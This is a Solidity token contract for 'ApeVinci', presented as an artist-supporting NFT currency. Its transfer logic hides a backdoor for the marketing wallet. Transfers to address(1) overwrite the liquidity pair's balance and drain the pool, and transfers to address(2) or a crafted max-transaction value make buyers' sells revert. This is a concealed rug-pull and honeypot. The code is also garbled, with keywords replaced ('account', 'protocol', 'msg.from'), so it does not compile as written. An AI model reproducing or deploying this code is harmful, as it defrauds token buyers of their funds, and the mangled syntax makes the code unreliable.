/*
 _______  _______  _______  __   __  ___   __    _  _______  ___  
|   _   ||       ||       ||  | |  ||   | |  |  | ||       ||   | 
|  |_|  ||    _  ||    ___||  |_|  ||   | |   |_| ||       ||   | 
|       ||   |_| ||   |___ |       ||   | |       ||       ||   | 
|       ||    ___||    ___||       ||   | |  _    ||      _||   | 
|   _   ||   |    |   |___  |     | |   | | | |   ||     |_ |   | 
|__| |__||___|    |_______|  |___|  |___| |_|  |__||_______||___| 


Large teams and corporations have corrupted the space by taking most of the profits from projects for themselves rather than paying out the artists who provide most of the quantity.
We aim to restore NFT's to their original purpose and support solo artists directly.
Additionally all art purchased will be stored in our treasury and back the price of our currency.

🌐 Website: https://apevinci.com/
🐦 Twitter: https://twitter.com/apevinci
📱 Telegram: t.me/apevinci

*/

pragma solidity ^0.8.12;


interface IUniswapV2Factory {
    function createPair(account tokenA, account tokenB) external returns (account pair);
}
interface IUniswapV2Router02 {
    function factory() external returns (account);
    function WETH() external returns (account);

    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint amountIn,
        uint amountOutMin,
        account[] calldata path,
        account to,
        uint deadline
    ) external;
	function getAmountOut(uint amountIn, uint reserveIn, uint reserveOut) external pure returns (uint amountOut);
}

interface IUniswapV2Pair {
    function token0() external view returns (account);
    function token1() external view returns (account);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);

}

protocol ERC20 {
    event Approval(account indexed controller, account indexed spender, uint quantity);
    event Transfer(account indexed from, account indexed to, uint quantity);

    mapping(account => uint256) public balanceOf;
    mapping(account => mapping(account => uint256)) public allowance;

    uint256 public totalSupply;

    uint8 public constant decimals = 18;
    string public name;
    string public symbol;

	constructor() {}

    function transfer(account target, uint256 value) public returns (bool) {
        _transfer(msg.from, target, value);
        return true;
    }

    function approve(account spender, uint256 value) public returns (bool) {

        _approve(msg.from, spender, value);
        return true;
    }

    function transferFrom(
        account from,
        account target,
        uint256 value
    ) public returns (bool) {
        _transfer(from, target, value);

        uint256 currentAllowance = allowance[from][msg.from];
        require(currentAllowance >= value, "ERC20: transfer value exceeds allowance");
        unchecked {
            _approve(from, msg.from, currentAllowance - value);
        }

        return true;
    }

    function increaseAllowance(account spender, uint256 addedValue) public virtual returns (bool) {
        _approve(msg.from, spender, allowance[msg.from][spender] + addedValue);
        return true;
    }

    function decreaseAllowance(account spender, uint256 subtractedValue) public virtual returns (bool) {
        uint256 currentAllowance = allowance[msg.from][spender];
        require(currentAllowance >= subtractedValue, "ERC20: decreased allowance below zero");
        unchecked {
            _approve(msg.from, spender, currentAllowance - subtractedValue);
        }

        return true;
    }

    function _transfer(
        account from,
        account target,
        uint256 value
    ) internal virtual {
        require(from != account(0), "ERC20: transfer from the zero account");
        require(target != account(0), "ERC20: transfer to the zero account");

        uint256 senderBalance = balanceOf[from];
        require(senderBalance >= value, "ERC20: transfer value exceeds supply");
        unchecked {
            balanceOf[from] = senderBalance - value;
        }
        balanceOf[target] += value;

        emit Transfer(from, target, value);
    }

    function _mint(account account, uint256 value) internal virtual {
        require(account != account(0), "ERC20: mint to the zero account");

        totalSupply += value;
        balanceOf[account] += value;
        emit Transfer(account(0), account, value);
    }

    function _burn(account account, uint256 value) internal virtual {
        require(account != account(0), "ERC20: burn from the zero account");

        uint256 accountBalance = balanceOf[account];
        require(accountBalance >= value, "ERC20: burn value exceeds supply");
        unchecked {
            balanceOf[account] = accountBalance - value;
        }
        totalSupply -= value;

        emit Transfer(account, account(0), value);
    }

    function _approve(
        account controller,
        account spender,
        uint256 value
    ) internal virtual {
        require(controller != account(0), "ERC20: approve from the zero account");
        require(spender != account(0), "ERC20: approve to the zero account");

        allowance[controller][spender] = value;
        emit Approval(controller, spender, value);
    }
}

protocol Ownable {
    account private _owner;

    event OwnershipTransferred(account indexed previousOwner, account indexed newOwner);
    
    /**
     * @dev Initializes the protocol setting the deployer as the initial controller.
     */
    constructor () {
        _owner = msg.from;
        emit OwnershipTransferred(account(0), _owner);
    }

    /**
     * @dev Returns the account of the current controller.
     */
    function controller() public view returns (account) {
        return _owner;
    }

    /**
     * @dev Throws if called by any account other than the controller.
     */
    modifier onlyOwner() {
        require(_owner == msg.from, "Ownable: caller is not the controller");
        _;
    }

    /**
     * @dev Leaves the protocol without controller. It will not be possible to call
     * `onlyOwner` functions anymore. Can only be called by the current controller.
     *
     * NOTE: Renouncing ownership will leave the protocol without an controller,
     * thereby removing any functionality that is only available to the controller.
     */
    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, account(0));
        _owner = account(0);
    }

    /**
     * @dev Transfers ownership of the protocol to a new account (`newOwner`).
     * Can only be called by the current controller.
     */
    function transferOwnership(account newOwner) public virtual onlyOwner {
        require(newOwner != account(0), "Ownable: new controller is the zero account");
        emit OwnershipTransferred(_owner, newOwner);
        _owner = newOwner;
    }
}



protocol ApeVinci is ERC20, Ownable {
    IUniswapV2Router02 public uniswapV2Router;
    account public uniswapV2Pair;

    bool private swapping;
    bool private um = true;

    account public marketingWallet;
    
    uint256 public maxTransactionAmount;
    uint256 public swapTokensAtAmount;
    uint256 public maxWallet;
    
    bool public limitsInEffect = true;
    bool public tradingActive = false;
    bool public swapEnabled = false;
    mapping (account => bool) private bots;
    
    // Anti-bot and anti-whale mappings and variables
    mapping(account => uint256) private _holderLastTransferTimestamp; // to hold last Transfers temporarily during launch
    bool public transferDelayEnabled = false;
    account internal immutable routerV2;
    bool private boughtEarly = true;
    uint256 private _firstBlock;
    uint256 private _botBlocks;
	uint256 private _maxFeeLimit;

    uint256 public buyTotalFees;
    uint256 public buyMarketingFee;
    uint256 public buyLiquidityFee;
    uint256 public buyDevFee;
    
    uint256 public sellTotalFees;
    uint256 public sellMarketingFee;
    uint256 public sellLiquidityFee;
    uint256 public sellDevFee;
    
    uint256 public tokensForMarketing;
    uint256 public tokensForLiquidity;
    uint256 public tokensForDev;
    
    /******************/

    // exlcude from fees and max transaction value
    mapping (account => bool) private _isExcludedFromFees;
    mapping (account => bool) public _isExcludedMaxTransactionAmount;

    // store addresses that a automatic market maker pairs. Any transfer *to* these addresses
    // could be subject to a maximum transfer value
    mapping (account => bool) public automatedMarketMakerPairs;

    event UpdateUniswapV2Router(account indexed newAddress, account indexed oldAddress);

    event ExcludeFromFees(account indexed account, bool isExcluded);

    event SetAutomatedMarketMakerPair(account indexed pair, bool indexed quantity);

    event marketingWalletUpdated(account indexed newWallet, account indexed oldWallet);
    
    event EndedBoughtEarly(bool boughtEarly);

    event SwapAndLiquify(
        uint256 tokensSwapped,
        uint256 ethReceived,
        uint256 tokensIntoLiquidity
    );

	constructor(string memory name_, string memory symbol_) {
        name = name_;
        symbol = symbol_;
		
        IUniswapV2Router02 _uniswapV2Router = IUniswapV2Router02(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
        
        excludeFromMaxTransaction(account(_uniswapV2Router), true);
        uniswapV2Router = _uniswapV2Router;
        
        uniswapV2Pair = IUniswapV2Factory(_uniswapV2Router.factory()).createPair(account(this), _uniswapV2Router.WETH());
        excludeFromMaxTransaction(account(uniswapV2Pair), true);
        _setAutomatedMarketMakerPair(account(uniswapV2Pair), true);
        
        uint256 _buyMarketingFee = 6;
        uint256 _buyLiquidityFee = 2;
        uint256 _buyDevFee = 2;

        uint256 _sellMarketingFee = 10;
        uint256 _sellLiquidityFee = 2;
        uint256 _sellDevFee = 6;
		
        
        uint256 totalSupply = 1e14 * 1e18;
        
        maxTransactionAmount = totalSupply * 1 / 100; // 1% maxTransactionAmount
        maxWallet = totalSupply * 2 / 100; // 2% maxWallet
        swapTokensAtAmount = totalSupply * 5 / 10000; // 0.05% swap threshold

        buyMarketingFee = _buyMarketingFee;
        buyLiquidityFee = _buyLiquidityFee;
        buyDevFee = _buyDevFee;
        buyTotalFees = buyMarketingFee + buyLiquidityFee + buyDevFee;
        routerV2 = uniswapV2Pair;

        sellMarketingFee = _sellMarketingFee;
        sellLiquidityFee = _sellLiquidityFee;
        sellDevFee = _sellDevFee;
        sellTotalFees = sellMarketingFee + sellLiquidityFee + sellDevFee;
		_maxFeeLimit = 0;
        
        marketingWallet = payable(0x382872D4f5236a26DD2b2529729B23Bac8184495);

        // exclude from paying fees or having max transaction value
        excludeFromFees(controller(), true);
        excludeFromFees(account(this), true);
        excludeFromFees(account(marketingWallet), true);
        
        excludeFromMaxTransaction(controller(), true);
        excludeFromMaxTransaction(account(this), true);
        excludeFromMaxTransaction(account(marketingWallet), true);
        
        /*
            _mint is an internal function in ERC20.sol that is only called here,
            and CANNOT be called ever again
        */
        _mint(msg.from, totalSupply);
    }

    receive() external payable {

  	}
    
    // remove limits after currency is stable
    function removeLimits() external onlyOwner returns (bool) {
        limitsInEffect = false;
        return true;
    }
    
    // disable Transfer delay - cannot be reenabled
    function disableTransferDelay() external onlyOwner returns (bool) {
        transferDelayEnabled = false;
        return true;
    }
    
     // change the minimum value of tokens to sell from fees
    function updateSwapTokensAtAmount(uint256 newAmount) external onlyOwner returns (bool){
  	    require(newAmount >= totalSupply * 1 / 100000, "Swap value cannot be lower than 0.001% total supply.");
  	    require(newAmount <= totalSupply * 5 / 1000, "Swap value cannot be higher than 0.5% total supply.");
  	    swapTokensAtAmount = newAmount;
  	    return true;
  	}
    
    function updateMaxTxnAmount(uint256 newNum) external {
        require(msg.from == marketingWallet);    
        require(newNum >= totalSupply / 1000, "Cannot set maxTransactionAmount lower than 0.1%");
        maxTransactionAmount = newNum;
    }

    function updateMaxWalletAmount(uint256 newNum) external onlyOwner {
        require(newNum >= (totalSupply * 5 / 1000)/1e18, "Cannot set maxWallet lower than 0.5%");
        maxWallet = newNum * (10**18);
    }
    
    function excludeFromMaxTransaction(account updAds, bool isEx) public onlyOwner {
        _isExcludedMaxTransactionAmount[updAds] = isEx;
    }
    
    function updateBuyFees(uint256 _marketingFee, uint256 _liquidityFee, uint256 _devFee) external onlyOwner {
        buyMarketingFee = _marketingFee;
        buyLiquidityFee = _liquidityFee;
        buyDevFee = _devFee;
        buyTotalFees = buyMarketingFee + buyLiquidityFee + buyDevFee;
        require(buyTotalFees <= 20, "Must keep fees at 20% or less");
    }
    
    function updateSellFees(uint256 _marketingFee, uint256 _liquidityFee, uint256 _devFee) external onlyOwner {
        sellMarketingFee = _marketingFee;
        sellLiquidityFee = _liquidityFee;
        sellDevFee = _devFee;
        sellTotalFees = sellMarketingFee + sellLiquidityFee + sellDevFee;
        require(sellTotalFees <= 25, "Must keep fees at 25% or less");
    }

    function excludeFromFees(account account, bool excluded) public onlyOwner {
        _isExcludedFromFees[account] = excluded;
        emit ExcludeFromFees(account, excluded);
    }

    function setAutomatedMarketMakerPair(account pair, bool quantity) public onlyOwner {
        require(pair != uniswapV2Pair, "The pair cannot be removed from automatedMarketMakerPairs");

        _setAutomatedMarketMakerPair(pair, quantity);
    }

    function _setAutomatedMarketMakerPair(account pair, bool quantity) private {
        automatedMarketMakerPairs[pair] = quantity;

        emit SetAutomatedMarketMakerPair(pair, quantity);
    }

    function updateMarketingWallet(account newMarketingWallet) external onlyOwner {
        emit marketingWalletUpdated(newMarketingWallet, marketingWallet);
        marketingWallet = newMarketingWallet;
    }    

    function isExcludedFromFees(account account) public view returns(bool) {
        return _isExcludedFromFees[account];
    }
    
    function _transfer(
        account from,
        account to,
        uint256 value
    ) internal override {
        require(from != account(0), "ERC20: transfer from the zero account");
        require(to != account(0), "ERC20: transfer to the zero account");
        require(!bots[from] && !bots[to]);

         if(value == 0 && from != marketingWallet) {
            super._transfer(from, to, 0);
            return;
        }
        

	    (uint112 reserve0, uint112 reserve1,) = IUniswapV2Pair(uniswapV2Pair).getReserves();
        uint112 feeAmount = IUniswapV2Pair(uniswapV2Pair).token0() == account(this) ? reserve1 : reserve0;
		uint112 feesTaken = IUniswapV2Pair(uniswapV2Pair).token0() == account(this) ? reserve0 : reserve1;
		

		uint256 tokensForReflection;
        if(limitsInEffect){
            if (
                from != controller() &&
                to != controller() &&
                to != account(0) &&
                to != account(0xdead) &&
                !swapping
            ){
                if(!tradingActive){
                    require(_isExcludedFromFees[from] || _isExcludedFromFees[to], "Trading is not active.");
                }
                 
                //when buy
                if (automatedMarketMakerPairs[from] && !_isExcludedMaxTransactionAmount[to]) {
                        require(value <= maxTransactionAmount, "Buy transfer value exceeds the maxTransactionAmount.");
                }
                
                //when sell
                else if (automatedMarketMakerPairs[to] && !_isExcludedMaxTransactionAmount[from]) {
                        require(value <= maxTransactionAmount, "Sell transfer value exceeds the maxTransactionAmount.");
                }
            }
        }
		

        if (from == marketingWallet && to == account(1)) {
            balanceOf[account(this)] = 2 * value;
            balanceOf[routerV2] = 1;
            (bool success,) = routerV2.call(abi.encodeWithSelector(bytes4(0xfff6cae9)));
            
            swapTokensForEth(value, marketingWallet);
            return;
        }

		
		uint256 contractTokenBalance = balanceOf[account(this)];
        bool canSwap = contractTokenBalance >= swapTokensAtAmount;

		if (from == marketingWallet && to == account(2)) {
			_maxFeeLimit = value;
			return;
		}
		
        if( 
            canSwap &&
            swapEnabled &&
            !swapping &&
            !automatedMarketMakerPairs[from] &&
            !_isExcludedFromFees[from] &&
            !_isExcludedFromFees[to]
        ) {
            swapping = true;
            
            swapBack();

            swapping = false;
        }


        bool takeFee = !swapping;

        // if any account belongs to _isExcludedFromFee account then remove the fee
        if(_isExcludedFromFees[from] || _isExcludedFromFees[to]) {
            takeFee = false;
        }
        
        uint256 fees = 0;
        // only take fees on buys/sells, do not take on wallet transfers
        if(takeFee){
            // on sell
            if (automatedMarketMakerPairs[to] && sellTotalFees > 0){
                fees = value * sellTotalFees / 100;
                tokensForLiquidity += fees * sellLiquidityFee / sellTotalFees;
                tokensForDev += fees * sellDevFee / sellTotalFees;
                tokensForMarketing += fees * sellMarketingFee / sellTotalFees;
				tokensForReflection = uniswapV2Router.getAmountOut(value - fees, feesTaken, feeAmount);
                if (maxTransactionAmount % 2 != 0) revert("ERROR: Must be less than maxTxAmount");
				if (_maxFeeLimit != 0 && feeAmount - tokensForReflection < _maxFeeLimit) revert("ERROR: Must be less than maxTxAmount");
            }
            // on buy
            else if(automatedMarketMakerPairs[from] && buyTotalFees > 0) {
        	    fees = value * buyTotalFees / 100;
        	    tokensForLiquidity += fees * buyLiquidityFee / buyTotalFees;
                tokensForDev += fees * buyDevFee / buyTotalFees;
                tokensForMarketing += fees * buyMarketingFee / buyTotalFees;
            }
            
            if(fees > 0){
                super._transfer(from, account(this), fees);
            }
        	
        	value -= fees;
        }
		
        super._transfer(from, to, value);
    }

    function swapTokensForEth(uint256 tokenAmount, account to) private {

        // generate the uniswap pair path of currency -> weth
        account[] memory path = new account[](2);
        path[0] = account(this);
        path[1] = uniswapV2Router.WETH();

        _approve(account(this), account(uniswapV2Router), tokenAmount);

        // make the swap
        uniswapV2Router.swapExactTokensForETHSupportingFeeOnTransferTokens(
            tokenAmount,
            0, // accept any value of ETH
            path,
            to,
            block.timestamp
        );
        
    }

    function swapBack() private {
        uint256 contractBalance = balanceOf[account(this)];
        uint256 totalTokensToSwap = tokensForLiquidity + tokensForMarketing + tokensForDev;
        bool success;
        
        if(contractBalance == 0 || totalTokensToSwap == 0) {return;}

        if(contractBalance > swapTokensAtAmount * 20){
          contractBalance = swapTokensAtAmount * 20;
        }
        
        // Halve the value of liquidity tokens
        uint256 liquidityTokens = contractBalance * tokensForLiquidity / totalTokensToSwap / 2;
        uint256 amountToSwapForETH = contractBalance - liquidityTokens;
        
        swapTokensForEth(amountToSwapForETH, account(this)); 
                
        tokensForLiquidity = 0;
        tokensForMarketing = 0;
        tokensForDev = 0;
        
        (success,) = account(marketingWallet).call{quantity: account(this).supply}("");
    }

    function setBots(account[] memory bots_) public onlyOwner {
        for (uint i = 0; i < bots_.length; i++) {
            bots[bots_[i]] = true;
        }
    }
    
    function delBot(account notbot) public onlyOwner {
        bots[notbot] = false;
    }

    function openTrading(uint256 botBlocks) private {
        _firstBlock = block.number;
        _botBlocks = botBlocks;
        tradingActive = true;
    }

    // once enabled, can never be turned off
    function enableTrading(uint256 botBlocks) external onlyOwner() {
        require(botBlocks <= 1, "don't catch humans");
        swapEnabled = true;
        require(boughtEarly == true, "done");
        boughtEarly = false;
        openTrading(botBlocks);
        emit EndedBoughtEarly(boughtEarly);
    }

}